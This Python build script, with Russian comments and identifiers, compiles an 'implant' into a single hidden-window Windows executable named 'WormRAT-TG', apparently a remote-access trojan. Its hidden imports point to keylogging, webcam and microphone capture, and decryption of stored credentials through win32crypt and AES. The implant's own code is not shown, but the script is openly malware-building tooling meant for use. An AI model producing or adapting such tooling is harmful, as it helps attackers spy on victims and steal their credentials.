#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Сборка импланта через PyInstaller
import os
import sys
import subprocess


def собрать():
    os.makedirs("build_tmp", exist_ok=True)
    os.makedirs("dist", exist_ok=True)
    аргументы = [
        sys.executable, "-m", "PyInstaller",
        "--onefile",
        "--noconsole",
        "--name", "WormRAT-TG",
        "--distpath", "dist",
        "--workpath", "build_pyi",
        "--specpath", "build_pyi",
        # hidden imports для ленивых импортов
        "--hidden-import", "pynput.keyboard._win32",
        "--hidden-import", "pynput.mouse._win32",
        "--hidden-import", "sounddevice",
        "--hidden-import", "pygame",
        "--hidden-import", "screen_brightness_control",
        "--hidden-import", "pycaw",
        "--hidden-import", "comtypes",
        "--hidden-import", "win32crypt",
        "--hidden-import", "Crypto.Cipher.AES",
        "--hidden-import", "cv2",
        "--hidden-import", "numpy",
        "--hidden-import", "PIL",
        "--hidden-import", "psutil",
        "--hidden-import", "keyboard",
        "implant/implant.py",
    ]
    print("[*] " + " ".join(аргументы))
    subprocess.run(аргументы, check=True)


if __name__ == "__main__":
    собрать()
